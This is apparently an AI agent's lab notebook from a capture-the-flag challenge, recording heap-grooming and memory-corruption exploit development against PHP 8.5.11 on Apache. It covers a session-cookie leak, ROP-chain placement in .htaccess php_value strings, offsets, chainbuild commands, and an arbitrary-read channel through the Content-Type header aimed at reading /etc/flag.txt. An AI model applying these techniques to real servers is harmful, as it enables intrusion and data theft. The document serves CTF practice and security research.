- Consequence: 24 of every 56 bytes are ini text; the other 32 bytes per stride are the chunk header plus the `zend_string` header (chunk header word, refcount = 1, hash computed from the string, length = 24). A `ret`-chain that pops 8 bytes at a time therefore hits 3 controllable words then 4 fixed header words per chunk. Raising the value length keeps the junk at 4 pops per chunk but makes our words dominate (L = 120 gives 15 ours against 4 junk).
- `chainbuild` gained `-vlen` (package var `valueLen`, default 24) which now drives `spec["len"]`, both branches of `place()`, `writeSpan()` and the `-out-hex` padding, so the controllable run inside one allocator stride is a tunable axis. Built `BUILD-OK`.
- Firing the measured model `-base 0x7f1947e00000 -heap 0x7f194b603018 -stride 0x38 -voff 32 -text-off 32 -vlen 24 -vals tmp/lab/vals-zend.txt` answers `500 571 ef5cc4926e43f52c` on all four streams, where the static baseline is `200 3431 865d9a2f3a09e5bd`. The error log calls it `php_value takes two arguments, PHP Value Modifier`, which is the quote-splitting failure: a pointer byte equal to `"` (0x22) inside a quoted value closes the string early. Pointer bytes to avoid are `0x00`, `0x22` and `0x5c`.
- Remote 2-D sweep `-huge` 16/32/64/128/256/512/1024 by `-ulen` 512/1024/4096/8192 through bridge 8446, `tmp/rem2d.tsv`: every row is `cookie=32 mode=0x0 hits=0` or a transport EOF row; no long cookie in 28 rows.
- Lab process rule: `pkill -x -f "<conf name>"`, because `pkill -x httpd -f conf` fails with "only one pattern can be provided". Keep exactly one instance per port or requests split across two servers and results alternate.

## 151 - Instance cookie-name axis, supplied-id axis, and the ini-slot clobber (2026-12-03 16:48Z)

Authoritative instance state for this section: lease renewed, `expires_at 2026-12-03T17:37:41Z`,
hostname `den-gode-gamle-web-server-8c26bda6ba880cb3-ctf.challs.challenges-nc3ctf.dk:1337`,
bridged locally to `127.0.0.1:8444` (exec_5278) and `127.0.0.1:8446` (exec_5191, sibling). The
hostname did not change across the renewals, so both bridges are still valid and usable in parallel.

### Cookie name is an observable, the value is not controllable

`-sname` sets both the POST session field name and the request `Cookie:` name. Swept 14 lengths
{1,4,8,12,16,20,22,24,26,28,32,40,48,64} at `-huge 32 -ulen 4096` (`tmp/remsnamelen.tsv`,
exec_5588) and three names again after the harness change:

| `-sname` | row |
|---|---|
| `PHPSESSID` | `cookie=32 cname="PHPSESSID"` |
| `ZZZZZZZZ` | `cookie=0 cname=""` |
| `Z`x24, and every other length | `cookie=0 cname=""` |

`cname=""` means the response carries no `Set-Cookie` at all, so a non-`PHPSESSID` name does not
produce a differently-sized cookie, it suppresses the cookie. `cookieValue()` reads the value of the
*first* `Set-Cookie` whatever its name, which is why the earlier `tmp/remsname.tsv` readings looked
like "wrong name = empty cookie". The row print now carries `cname=%q` (`cookieName(craw)`, row
printf in `challenges/Den_gode_gamle_web_server/tools/go/dgwsleak/main.go`) so a name reading and a missing cookie are distinguishable.
Rebuilt `bin/dgwsleak3`.

### The supplied session id does not set the printed length

`-sid` swept to 32/40/64/128/256/512/1024/4096 characters, twice: once with `A` (hex alphabet) and
once with `u` (valid under `sid_bits_per_character=6`, not hex). Every row is `cookie=32 ...
nonhex=0`. Because a `u`-filled id would echo back non-hex characters, the server regenerates the id
on every request: `session.use_strict_mode` is on and the printed length is `PS(sid_length)` = 32.
So the leak cannot be steered by sending a longer id; it has to come from the id `zend_string`'s
`len` being clobbered.

### Memory pressure is not the switch

`tmp/remmem.tsv` (exec_5533): `-ulen` {4096,8192} x `-n` {4096,8192,16384,24576,32768} = 16 MiB to
256 MiB of POST body per row, 10 rows, all `cookie=32 prod=200 cons=200`. `tmp/remcold.tsv`
(exec_5523) resets the pod before each row over `-ulen` {31,32,33,34,36,40} x `-n` {2048,8192}: 12
rows, all 32. `tmp/remcold4k.tsv` (exec_5565) resets the pod per row at `-ulen 4096` over `-huge`
{16,64,128} x `-n` {841,1489} - the lab's leaking size class, cold: 6 rows, all 32. A verbatim
replay of the lab recipe (`-huge 64 -ulen 4096 -n 1489 -fsize 64 -foff 0 -rotate 0 -warmup 4 -pairs
4`) gives `prod=200 cons=200 cookie=32`.

### The ini value slot itself is clobbered

`tmp/lab3/cmplive-error.log` from the groomer run does not only show the 26 ruler strings. It also
shows the serialize-handler slot holding raw heap bytes:

```
Fatal error: PHP Request Shutdown: Serialization handler "@..." cannot be found
Fatal error: PHP Request Shutdown: Serialization handler "...\x19\x7f" cannot be found
```

`0x...7f` tail is a `0x7F...` pointer, so `PS(serialization_handler)` was read out of a `zend_string`
whose contents had been overwritten by heap data. Same mechanism as the cookie leak: the ini entry
value `zend_string` is a reusable block. This is why the handler name is a good secondary read of
worker state, and why the `CACA...` handler costs a worker restart on every row (the fatal happens at
request shutdown).

### lab3 is a faithful leak lab

`tmp/lab3/` is my own copy of the leak lab (lab2's `php.ini` and `htdocs/index.php`, conf derived
from `cmplive2.conf` with `tmp/lab2` -> `tmp/lab3` and `Listen 8373`). It behaves identically to
lab2, and every lab (8140, 8371, 8373) loads `work/libphp.so` and reports `Apache/2.4.66 (Unix)
PHP/8.5.11`, the same PHP as the instance. The two Docker containers are 8.4.26.

Variant probes with `tmp/lab3/matrix.sh` (shape `-huge 64 -ulen 4096 -n 841 -fsize 64 -foff 0 -pairs
4 -warmup 4 -plain`); the source file is `tmp/lab3/htaccess.clean`, 34 ASCII lines = 8 base lines
plus 26 groomer strings of 24 chars, variant files under `tmp/lab3/variants/`:

| variant | content | result |
|---|---|---|
| `htaccess.clean` | 8 base incl. `serialize_handler "CACA..."` + 26 groomers | GET 000/200, rows `cookie=0` (worker restarts per row) |
| `.htaccess.base` (399 B) | base only | GET 200, `cookie=32` |
| `.htaccess.chain.keep` (1818 B) | chain spec | GET 500, `cookie=0` |
| serialize handler only (`CACA`) | 1 line | `cookie=0`, fatal at shutdown every row |
| drop one of `memory_limit`, `post_max_size`, `upload_max_filesize`, `upload_progress.enabled`, `html_errors` | 33 lines | all `cookie=32` |
| `base8` (first 8 lines) | incl. CACA handler | GET 500, `cookie=0` |
| `groomers` (lines 9-34) | 26 strings only | GET 000, `cookie=0` |

Single-variable probes on 8140 (instance ini + libphp 8.5.11): `memory_limit "4096M"` -> 32,
`session.serialize_handler "php_serialize"` -> 32, `memory_limit "512M"` -> 32. Neither value is the
switch; the handler only decides whether a row is served.

Open caveat: `tmp/lab2/htdocs/.htaccess` (1818 B, md5 `10ac5f2ee710a3155939aec8494a007c`) is a
*binary* file and Apache logs `php_value takes two arguments, PHP Value Modifier`, so the file that
produced the 17:06 `cookie=4096 mode=0x7f1b55800000 hits=99` capture is not the file on disk now. The
4096-byte capture in `tmp/labck-0-4096.bin` is still the reference for what a hit looks like, but the
minimum ini set that produced it has to be re-derived before it can be mapped to a request knob.

### Harness / process rules learned

- Build the harness from inside its package dir, which now has its own `go.mod`:
  `cd challenges/Den_gode_gamle_web_server/tools/go/dgwsleak && CGO_ENABLED=0 GOPROXY=off go build -o ../../../../bin/dgwsleak3 .`.
  It used to live in `tmp/dgwsleak/` under the root module, where a build from the repo root
  failed with "main module (nc3ctf) does not contain package".
- `tmp/lab3/matrix.sh` restarts the single-worker httpd per variant with `kill $(cat
  tmp/lab3/cmplive.pid)`; two runs of it were killed by SIGTERM (exit 143) at ~440 ms and one probe
  got `get=000` because `( ... & )` needs a longer settle than 2 s to bind 8373. Prefer one variant
  per `exec_command` so a failed restart costs one row.
- A long randomised hunt is in flight: `-rand 500 -seed 99` through 8444 into `challenges/Den_gode_gamle_web_server/tools/sweeps/remrand99.tsv`
  (exec_5611). Rows tagged `near` (32 chars but not plain hex) are the candidate observable, since
  `use_strict_mode` fixes the length at 32 and only the bytes can be clobbered.

## 135. ZendMM chunk geometry is the real axis (2026-12-03 17:51)

`heap.php` on the private lab worker gave the first *measured* view of where the
`.htaccess` `php_value` strings live, and it replaces the modelled layout:

- The strings are in the `[anon:zend_alloc]` mapping (this worker
  `7fb882e00000-7fb883000000`), not in `[heap]`. Searches that only read `[heap]`
  come back empty, which is why early needle sweeps found nothing.
- A stored value is a ZendMM chunk: three header words (`0000006100000010`,
  `0`, length `0x87`) followed by the text, so **text = chunk + 0x18**, not +0x20.
- **Chunk stride = align16(32 + stored length).** Measured: 24-byte values sit at
  stride `0x38` (56) and 120-byte values at stride `0xa0` (160). This single rule
  explains the earlier `0x38` measurement and predicts any value length.
- Consequence for the chain: a value of length L gives `(L)/8` contiguous
  controllable words before the next chunk's three header words. A chain of about
  312 bytes therefore fits in **three** 120-byte values, with no junk pops, so
  `chainbuild` should run `-stride 0xa0 -voff 24 -text-off 24 -vlen 120` and let
  the chain span three consecutive ini values.

Firing the measured geometry (base `0x7fb87f400000`, anchor = `session.referer_check`
text at `0x7fb882e08158`, table `tmp/lab/vals-a0.txt`) puts the chain into values
3, 4 and 5 plus the flag path at 20, and the body digest changes from
`865d9a2f3a09e5bd` to `ef5cc4926e43f52c` (500, 571 bytes). The error log says the
500 is only Apache parsing the file:

    [core:alert] .htaccess: php_value takes two arguments, PHP Value Modifier

so the current blocker is quoting, not the chain: a 120-byte value holding pointer
bytes contains `"` (0x22) and the value is split at parse time. `-entry-shift`
72/80/88/96 all return the identical digest, i.e. the shift does not reach the
fault; the bytes that survive the split are what runs.

`mkhtclean.py` now takes `VL` (pad target) and `OVERRIDES` (JSON
`{"<index>": "<hex>"}`) so one generator produces both the plain ini and the
chain-carrying ini, and its values are backslash-escaped. Escaping does not remove
the 500, so the value must be chosen to avoid 0x22 outright (`-ptrbytes 6` and
picking the value length that keeps pointer bytes clear of 0x22 is the next lever).

Two worker-side facts to keep in mind: Apache caches the per-directory config, so a
value string only changes when the child re-reads `.htaccess`, and prefork children
each own a separate `zend_alloc` mapping, so a maps read and a needle search must
land on the same child (retry until the search returns hits).

Also `session.name` sets the emitted `Set-Cookie` name verbatim, so `dgwsleak` must
be given `-sname` equal to the stored (padded) value or rows read `cookie=0`.

## 152 - Instance header-size cliff, GET has no cookie, and the htdata candidates (2026-12-03 16:55Z)

### Response headers of a plain GET

```
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 16:50:38 GMT
Server: Apache/2.4.66 (Ubuntu)
X-Powered-By: PHP/8.5.11
Vary: Accept-Encoding
Content-Length: 3431
Content-Type: text/html; charset=UTF-8
```

No `Set-Cookie`, with or without a `Cookie: PHPSESSID=<32 hex>` request header. The cookie only
appears on the producer/consumer POST flow, so every candidate row must come from a pair. Note the
`(Ubuntu)` build tag; the labs report `(Unix)` for the same `Apache/2.4.66` plus `PHP/8.5.11`.

### Extra cookie bytes: flat, then a cliff

`tmp/remck3.tsv` (exec_5631), `-huge 32 -n 200 -ulen 4096 -cn 16 -clen <L>`, one pair per row:

| `-clen` | `ckx` (extra cookie bytes) | row |
|---|---|---|
| 0 | 142 | `cookie=32 prod=200 cons=200` |
| 32 | 638 | `cookie=32` |
| 64 | 1150 | `cookie=32` |
| 128 | 2174 | `cookie=32` |
| 192 | 3198 | `cookie=32` |
| 256 | 4222 | `cookie=32` |
| 384 | 6270 | `cookie=32` |
| 512 | 8318 | `cookie=0` + write reset by peer |
| 768 | 12414 | `cookie=0` + reset |
| 1024 | 16510 | `cookie=0` + reset |

The header-size axis is flat below the cliff and kills the connection above it; the cliff sits
between 6270 and 8318 bytes. The same regime appeared in the randomised hunt, which is how the axis
was found.

### Stride-aligned upload and file geometry

The lab geometry says a stored value is a ZendMM chunk of `align16(32 + len)`, so a 120-byte value
has a clean `0xa0` stride with no header pops. `120` was not in the earlier `-fsize` lists, so
`tmp/remgeom.tsv` (exec_5658) sweeps `-fsize` {112,118,120,122,128} x `-ulen` {120,4096} on the
instance. Rows so far `cookie=32 prod=200 cons=200`.

### ini routes on the instance

| route | result |
|---|---|
| `PUT /.user.ini` | `405 Method Not Allowed` |
| `GET /.user.ini` | `404`, 313-byte body: the file does not exist |
| upload with `-fname .user.ini -ffile tmp/user.ini.probe` | served, row `cookie=32 cname="PHPSESSID"`, and `GET /.user.ini` still 404 |
| `GET /.htaccess` | `403` (earlier lease), no ini effect |

So the file-part name does not create a `.user.ini` in the served directory, and the instance's ini
is fixed for this lease: the 26 groomer strings cannot be injected from the request side beyond the
cookie grooming already swept.

### htdata is a runtime choice, not a symbol

`exploit.py` documents `htdata_offset` as "the Zend MM chunk-relative offset of the live 167-byte
string used as fake HashTable", with three built-in profiles `0x690D8`, `0x6A0D8`, `0x6E0D8` (the
profiles differ by `0x1000` because of a per-image layout shift), and `--htdata-offset` overrides it.
`nm -D` on `work/libphp.so` (8.5.11) exposes no `upload_progress` symbol, so it cannot be verified
statically. `tmp/pn/offsets-instance.env` currently carries the container-derived `0x690d8`.

Rule for the stage-2 run: do not trust one `htdata` value. When a hit lands, try the three candidates
in order `{0x690d8, 0x6a0d8, 0x6e0d8}` against the same leaked cookie, since a wrong choice shows up
as stage 2 not sticking rather than as a clean failure. `ZIF_OFFSET=0x59d8e0` and `DTOR_OFFSET=0x7b2dd0`
stay as recorded.

### Randomised hunt state

`challenges/Den_gode_gamle_web_server/tools/sweeps/remrand99.tsv` (exec_5611, `-rand 500 -seed 99`): every row is `cookie=32 cname="PHPSESSID"` or
the `cookie=0 cname=""` transport row. No `near` and no `LEAK` in the completed portion. Combined
with the fixed-shape grids, the instance has now been read flat across `-huge`, `-ulen`, `-n`,
`-fsize`, `-foff`, `-fill`, `-pvlen`, `-cn/-clen`, `-ck`, `-sname`, `-sid`, `-ppos`, `-fparts`,
`-chunk`, `-predup`, `-pgap`, `-delay`, `-warmup`, `-rotate`, `-churn`, `-plainprod` and `-keepalive`.

## 153 - Lease extends without a pod reset; stride geometry is flat (2026-12-03 16:56Z)

### `ctf instance 26 extend` keeps the warm worker

```
$ ./bin/ctf instance 26 extend
status 200
{"apiVersion":"v1",
 "connection_strings":["wget https://den-gode-gamle-web-server-8c26bda6ba880cb3-ctf.challs.challenges-nc3ctf.dk:1337"],
 "expires_at":"2026-12-03T17:39:59Z",
 "flight_name":"den-gode-gamle-web-server-8c26bda6ba880cb3-ctf",
 "flight_plan":"den-gode-gamle-web-server","kind":"flight-ops-sta..."}
```

`extend` is the cheaper renewal than `terminate` plus `create`: the same flight name survives, so the
hostname is unchanged, the local TLS bridges on 8444 and 8446 keep working, and the Apache prefork
children keep their already-grown `zend_alloc` mappings instead of starting cold. An extend bought
about 45 minutes at 16:55Z. `./bin/ctf instance 26 status` is not a verb; the usage line is
`ctf instance <id> [create|extend|terminate]`, and `ctf challenge 26` returns the HTML page rather
than the JSON instance block.

Renewal rule for this challenge: prefer `extend`, and use `terminate` plus `create` only when a cold
worker pool is the variable under test.

### Stride-aligned geometry, complete

`tmp/remgeom.tsv` (exec_5658) finished all ten rows on the instance with `-huge 32 -n 200 -foff 0
-rotate 0 -warmup 2 -pairs 2`:

| `-fsize` | `-ulen 120` | `-ulen 4096` |
|---|---|---|
| 112 | `cookie=32 prod=200 cons=200` | `cookie=32` |
| 118 | `cookie=32` | `cookie=32` |
| 120 | `cookie=32` | `cookie=32` |
| 122 | `cookie=32` | `cookie=32` |
| 128 | `cookie=32` | `cookie=32` |

The `0xa0`-stride length 120, both as the upload field name and as the file part size, behaves like
every other length. Row times stay between 1.0 s and 4.6 s, so the shape is cheap enough to include
in a wider randomised mix later.

### Largest huge-page pool at the leaking upload length

The `-ulen 4096` cold sweep covered `-huge` {16, 64, 128}. `tmp/remhuge512.tsv` (exec_5666) fills the
gap at `-huge 512` with `-n` {841, 1489, 2048} and the lab's `-fsize 64 -foff 0 -warmup 4 -pairs 4`,
one row per pool size. Rows at this pool size previously cost 34 to 58 seconds each.

## 154 - Fine upload length, the huge-512 gap, the PoC's own stage-1 shape, and the lab3 pad target (2026-12-03 16:59Z)

### Fine upload length on the instance is flat

The one lab hit we ever recorded printed `cookie=4096` while the row ran `-ulen 4096`, so the leaked
length tracked the upload length. If that link is real, sweeping the length finely should move the
leak. `tmp/remulfine.tsv` (exec_5675) ran `-huge 32 -n 200 -fsize 64 -foff 0 -rotate 0 -warmup 2
-pairs 2` at `-ulen` 24, 32, 40, 48, 56, 64, 72, 80, 88, 96, 104, 112, 120, 128, 136, 256, 512, 1024.
All eighteen rows read `cookie=32 prod=200 cons=200` in 1.0 to 3.0 seconds. The length axis does not
move the printed cookie length on the instance.

### Largest huge-page pool at the leaking upload length

`tmp/remhuge512.tsv` (exec_5666) filled the gap the earlier cold sweep left at `-huge 512` with
`-ulen 4096 -fsize 64 -foff 0 -warmup 4 -pairs 4`:

| `-n` | row |
|---|---|
| 841 | `cookie=32 prod=200 cons=200`, 42.4 s |
| 1489 | `cookie=32`, 49.9 s |
| 2048 | `cookie=32`, 46.7 s |

### The PoC driver reaches the instance and reads the same cookie

The driver takes `-host` and `-port` separately; `-host 127.0.0.1:8444` fails with
`dial tcp: lookup 127.0.0.1:8444: no such host`. With `-host 127.0.0.1 -port 8444` it runs:

```
$ ./bin/dgwspoc10 -host 127.0.0.1 -port 8444 -path /index.php
attempt 1 b1: HTTP/1.1 200 OK bytes=3713 cookie=32 decoded=32
```

So "just use the PoC" and "use the harness" see the same instance state. Sweeping the driver's own
stage-1 knobs, which the harness does not expose (`-stage1-n` filler count, `-afields` A field count,
`-ka` same-connection), gives the same answer in all twelve completed rows of `tmp/rimpoc.tsv`
(exec_5689): `bytes=3713 cookie=32 decoded=32`, and `ptrs=0` when `-ka` is on. Rows with `-ka` carry
36 extra response bytes and still report 32 cookie characters.

### The lab3 ini pad target does not decide the leak either

`tmp/lab/mkhtclean.py` writes the eight base ini lines plus the 26 groomer `php_value` strings, each
padded so every stored value lands in the same ZendMM chunk, which is what fixes the stride between
consecutive ini values. `VL` sets that padded length. Two sweeps on lab3 (port 8373), one row per
value with the recipe `-huge 64 -ulen 4096 -n 841 -fsize 64 -foff 0 -pairs 4 -warmup 4`:

| sweep | `VL` | row |
|---|---|---|
| `tmp/lab3vl.tsv` (default `-sname`) | 16, 24, 32 | `GET=200 cookie=0 cname=""` |
| `tmp/lab3vl2.tsv` (`-sname` set to the padded stored name) | 24, 40, 56, 72, 88, 104, 120, 136, 168 | `GET=200 cookie=0 cname=""` |

Matching `-sname` to the stored value matters for reading the cookie, but it does not change the
outcome: with the generator's ini the instance-equivalent lab reports no `Set-Cookie` at all, while
the 399-byte `.htaccess.base` reports `cookie=32`. The generator is therefore not the configuration
behind the 17:06 4096-byte capture, and the minimum ini set behind that capture is still unproven.

Two scripts were needed because a `pkill` pattern inside a shell loop also matches the loop's own
command line: `tmp/lab3/vlsweep.sh` and `tmp/lab3/vlsweep2.sh` keep the pattern out of the parent by
running from a file.

### Randomised hunt

`challenges/Den_gode_gamle_web_server/tools/sweeps/remrand99.tsv` (exec_5611) is past 125 rows with no `near` and no `LEAK`. Its only non-32 rows
are the transport rows already described in section 152.

## 155. Two live axes on the stage-2 response: the value fill byte and the knob index

The stage-2 response in the private lab had been stuck on one pair of observations, `500 571
ef5cc4926e43f52c` or the baseline `200 3431 865d9a2f3a09e5bd`, and eleven parameter combinations
reproduced the 500 exactly. Two new axes in `chainbuild` separate them.

**Axis one: `-fill`.** `chainbuild` builds each `php_value` string as `make([]byte, valueLen)`, so
every byte the chain does not write was zero. The new `-fill <byte>` flag pre-fills the fresh value
before any word lands on it. Sweeping the fill byte with everything else fixed (libphp base
`0x7fb87f400000`, anchor `0x7fb882e08158`, `-stride 0xa0 -voff 24 -text-off 24 -vlen 120 -ptrbytes
6`, table `tmp/lab/vals-a0.txt`) gives a clean split:

| `-fill` | response |
|---|---|
| `0x00` | `500 571 ef5cc4926e43f52c` |
| `0x41`, `0x7f`, `0x30`, `0xc3`, `0x01` | `200 3431 865d9a2f3a09e5bd` |

So the 500 is not the chain running: it is the value's *untouched tail*. A run of zeros there makes
Apache store the string as effectively empty, and the empty `php_value` is what produces the error
page. Any non-zero fill gives the ordinary page. That also means the 571-byte digest was never
evidence about the chain, which is why eleven chain variations shared it.

**Axis two: which knob carries the chain.** With `-fill 65` fixed, moving the chain to a different
`php_value` changes the response, so the knob index is real information. `chainbuild` takes the
chain anchor from `-heap`, and value `k` sits at `anchor + 0xa0*(k-3)`, so each knob is one flag
change.

| knob | name | response with `-fill 65` |
|---|---|---|
| 3 | `session.referer_check` | `200 3431` |
| 4 | `session.cookie_path` | `200 3431` |
| 5 | `session.cookie_domain` | `200 3431` |
| 8 | `include_path` | `500 571` |
| 9 | `default_charset` | `500 571` |
| 11 | `session.upload_progress.prefix` | `200 3431` |
| 12 | `session.upload_progress.name` | `200 3431` |

`include_path` and `default_charset` are the two knobs whose corrupted entry changes what the
request returns. Both are `PHP_INI_ALL` entries with an `on_modify` that affects request handling
(`default_charset` sets the output encoding), which fits a corrupted entry being read during the
request rather than only at config parse. These two are the knobs to work: a third response digest
on one of them would be the chain actually producing output.

Current best invocation, recorded so a re-measure reproduces it:

```
./bin/chainbuild -stage chain -base $((16#7fb87f400000)) -heap $((16#<anchor+0xa0*(k-3)-24>)) \
  -stride $((16#0a0)) -voff 24 -text-off 24 -vlen 120 -fill 65 -ptrbytes 6 \
  -vals tmp/lab/vals-a0.txt -flag-path /etc/flag.txt -out tmp/lab/spec-k<k>.json
python3 -c "import json;json.dump(json.load(open('tmp/lab/spec-k<k>.json'))['values'],open('tmp/lab/ovr-k<k>.json','w'))"
VL=120 DOC=$PWD/tmp/lab2/htdocs OVERRIDES=$PWD/tmp/lab/ovr-k<k>.json python3 tmp/lab/mkhtclean.py
```

The instance lease was extended and now runs to `2026-12-03T18:01:49Z`.

## 155 - Additive ini search, the randomised-hunt correlations, and the layout axes (2026-12-03 17:05Z)

Lease: `extend` at 17:01:48Z gave `expires_at 2026-12-03T17:55:31Z`, same
hostname, so the pod and its warm prefork children were kept. Two bridges are
still live and usable in parallel: my socat on `127.0.0.1:8444`
(`exec_5278`) and the sibling's on `127.0.0.1:8446` (`exec_5191`).

### Additive ini search on lab3 (`challenges/Den_gode_gamle_web_server/tools/sweeps/lab3add.tsv`)

`tmp/lab3/addht.py` writes the 8 accepted base `php_value` lines from
`tmp/lab/mkhtclean.py` plus exactly **one** of the 26 padded groomer lines, so
the question was whether a single ini entry is what turns the leak on. One leak
row per variant (`-huge 64 -ulen 4096 -n 841 -fsize 64 -foff 0 -pairs 4
-warmup 4 -plain`, lab3 on 8373):

| variant | cookie |
|---|---|
| `base` (8 lines only) | 32 |
| `add=0` (`session.name`, padded) | 0 (`cname=""`, the name changed) |
| `add=1` … `add=25` (one groomer line each) | 32 |

Conclusion: no single groomer entry produces the long cookie, so the recorded
`cookie=4096` capture needs either a combination of groomer lines or something
that is not in this 26-line list at all. `add=0` only shows that `-sname` must
match the padded stored `session.name` to read any cookie.

### Randomised hunt correlations (`challenges/Den_gode_gamle_web_server/tools/sweeps/remrand99.tsv`, 189 rows)

`-rand 500 -seed 99` against 8444 finished with **0 rows outside
{cookie=32, cookie=0}**, so the instance still never returns a long or non-hex
cookie. Correlating the cookie class against each randomised knob shows the
axes are uncorrelated (every value appears in both classes), except the known
`ckx` cliff: `ckx` up to 6142 keeps the 200/200 round trip, `ckx=9214` rows are
the reset class (`cookie=0`).

### Layout axes now covered on the instance

* Query-string axis `challenges/Den_gode_gamle_web_server/tools/sweeps/remq.tsv` (`-gn` {0,1,8,64,256,1001,2048} x `-glen`
  {8,64,256}, cheap shape `-huge 32 -ulen 4096 -n 841 -fsize 64 -foff 0 -pairs
  4 -warmup 4`): every row `cookie=32 prod=200 cons=200`, 1.8-5.2 s. `$_GET`
  entries are allocated before the script starts the session, so this was the
  cleanest remaining "what sits in front of the id chunk" knob and it is flat.
* Exact lab leak tuple across `huge` `challenges/Den_gode_gamle_web_server/tools/sweeps/remhg.tsv` (`-huge`
  {8,16,24,32,48,64,96,128,192,256} x `-n` {500,841,1489}, `-ulen 4096 -fsize
  64 -foff 0 -pairs 4 -warmup 4` via 8446): every row `cookie=32`, 0.9-2.4 s
  for the small sizes. So the tuple that leaks in a single-worker lab does not
  leak in any of the ten `huge` sizes on the instance either.

Together with §152-§154 (extra-cookie bytes, upload length fine sweep,
stride-aligned `-fsize`, huge-512 gap, the PoC's own stage-1 knobs) the
instance's stage-1 response is `cookie=32` for every request-shape choice
tested, while the same binaries leak in the private lab. The remaining
unexplained variable is therefore per-child heap state, not request shape and
not a single ini entry.

## 156. The ini entry is an arbitrary-read primitive, and the values live in `[heap]`

Two structural facts measured directly in lab2 (`tmp/lab2`, port 8371, TLS front
8447). They change how the chain is aimed, and they explain why eleven chain
variations shared one response digest.

**The `AH02430` log line is a read channel.** When the corrupted entry carries
`default_charset`, Apache emits

```
[http:error] AH02430: Response header 'Content-Type' value of
'text/html; charset=<bytes>' contains invalid characters, aborting request
```

so `tmp/lab2/cmplive-error.log` prints the entry's value string verbatim. The
500 body itself (`571` bytes, `ef5cc4926e43f52c`) carries no PHP detail, and the
200 body (`3431` bytes, `865d9a2f3a09e5bd`) is the plain index page, so this log
line is the only per-request text the corrupted entry gives back.

**The value pointer sits at entry offset `0x28`.** `chainbuild` grew
`-value-ptr <addr>` and `-value-ptr-off <off>` (default `0x28`) which write
`putAbs(vals, valuePtrOff, uint64(valuePtr))`. Sweeping the offset prints the
injected word at exactly that distance into the echoed string, one step per 8:

| `-value-ptr-off` | where the aimed word appears in `charset=` |
| --- | --- |
| 24 | position 0 |
| 32 | position 8 |
| 40 | position 16 |
| 48 | position 24 |
| 56 | position 32 |
| 64 | position 40 |
| 72+ | past the value, the neighbouring chunk's words |

With `-ptrbytes 8` the line reads `charset=X\x81\xe0\x82\xb8\x7f` for
`-value-ptr 0x7fb882e08158`: the whole aimed word, high halves included. With
`-ptrbytes 6` the same aim runs on into `AAAA…` and the following chunk. So the
entry's value field is entry+`0x28`, and aiming it reads any NUL-terminated
string in the process back through the log. That is the arbitrary-read primitive
to re-validate a leaked libphp base with, and to read the flag once `read()` has
run.

**The ini value strings live in the worker's own `[heap]`, not
`[anon:zend_alloc]`.** `heap.php?n=checkABC` finds the `session.referer_check`
text at `55e5fba75ce8` and the next value at `55e5fba75d68`, i.e. inside the
brk heap that `heap.php` reports as `HEAP lo=55e5fb76a000 hi=55e5fba82000`. A
`w=` window over that run shows the `.htaccess` text, then one block per ini
entry laid out as value text, then `php_value`, the knob name, `on_modify` and
two pointers into `httpd`'s own rodata:

```
55e5fba75d60  …  "e html_errors "1ABCDEFGHIJKLMNOP…   <- value text, PAD fill
55e5fba75e20  …  PABCDEFGphp_value.BCDEFG…           <- next entry's name
55e5fba75e40  0000555ebf7ae508 0000555ebf7ae58b      <- httpd-side pointers
```

Consecutive value strings are `0x40` apart with the text at chunk+`0x18`, and
the neighbouring chunks carry an `0x10`-stepped counter. The old
`tmp/lab/vals-a0.txt` table was derived from `[anon:zend_alloc]` with a `0xa0`
stride, so every chain built from it aimed at the wrong block. Both zend_alloc
mapping and the ini cluster exist per child, and a child's layout changes when
the child changes, which is why a read that worked once can return nothing.

**Fill byte.** `-fill` writes `byte(fillByte)` into a fresh value before the
chain words land. `-fill 65` (`A`) shows in memory as `0x87` (`x`) because
Apache upper-cases the charset; only the untouched `0x00` tail produces the
500/`ef5cc4926e43f52c` page, so the 500 reports the value's zero tail, not a
running chain. `-ptrbytes 8` keeps the aimed word intact and shortens the echoed
string to exactly that word.

**Still open.** `heap.php?n=NC3{` misses after the chain is installed and
fired, so `read()` has not run yet. Next: rebuild the address table from the
`[heap]` addresses above, install with the corrected table, fire once, and scan
for `NC3{` again.

**Single child.** `tmp/lab2/cmplive2.conf` is pinned to
`StartServers 1 / MinSpareServers 1 / MaxSpareServers 1`; two children (pids
247, 248) still served one burst, so re-check the child count whenever a
measurement disagrees with the model.

## 157. Measured entry geometry in the worker's own `[heap]` (lab2, one child)

`measure.sh` now does scan -> table -> build -> install -> fire -> read-back in one
run, so every step hits the same prefork child. Latest child: `[heap]
lo=55e5fb76a000 hi=55e5fba82000`, libphp map line
`7f4f05075000-7f4f05140000 rw-p 01675000` -> base `0x7f4f03a00000`,
`include_path` value text `0x55e5fba79280`, `default_charset` value text
`0x55e5fba79316`, stride `0x96` (per-child; earlier child gave `0x123`).

Two facts came out of the `-value-ptr` experiments:

1. **The echoed string is the entry's `value` pointer, and it points 32 bytes
   into our value text.** With `-voff 0 -text-off 0 -fill 65 -ptrbytes 6` and
   `-value-ptr <include_path text>`, `AH02430` prints
   `charset=AA\x02\xce\xb9\x03O\x7fAA\x03`. The word written by `-value-ptr` lands at
   text offset `0x38` (visible in `spec-*.json` for knob 9), and the echoed string
   starts 8 bytes earlier, so `entry = value_text - 32`. The old `-entry-shift`
   default of 24 is therefore wrong for this block; 32 is the measured value.
2. **`-value-ptr-off` does not move the echoed string.** Sweeping it over
   16/24/32/40/48/56/64/72/80 printed the identical bytes every time, because that
   flag writes inside the chain block that `putAbs(vals, 0x48+i*8, ...)` also
   writes, not the `value` field Apache reads. The `value` pointer field is fixed at
   `entry+0x28`, i.e. text offset 8, so the aimed word belongs at text offset 8.

Read-back confirms the install path: `heap.php?n=NC3%7B` hits `/etc/flag.txt` in
`[heap]`, and knob 20's text starts with `/etc/flag.txtAAAA…`, so the overrides from
`mkhtclean.py` do reach this child. `include_path` (knob 8, not a chain knob) keeps
its original `".:includeABCDEFGHIJKLMNOP…` text, as expected.

Still open: the chain's `read()` has not run - `n=NC3%7B` misses after the fire. The
next axis is the entry position itself: sweep `-entry-shift` around 32 (30, 32, 34,
36) with `-text-off 8` so the aimed word sits at string position 0, then aim at the
`include_path` text to prove arbitrary read, and at the chain's own `read()` buffer
to get the flag.

## 158. The read channel is the Content-Type header, and probes need a fresh child

Firing the `leak` stage showed the header itself carries the string:

```
Content-Type: text/html; charset=UTF-8ABCDEFGHIJKLMNOP…
```

so the ini value string of `default_charset` reaches the client in the response
header, and `AH02430` appears only when that string contains a byte above 0x7f.
Stage 2's file read therefore has to reach the body through the chain's
`write(1, buf, 64)`; the header channel only mirrors the ini value string.

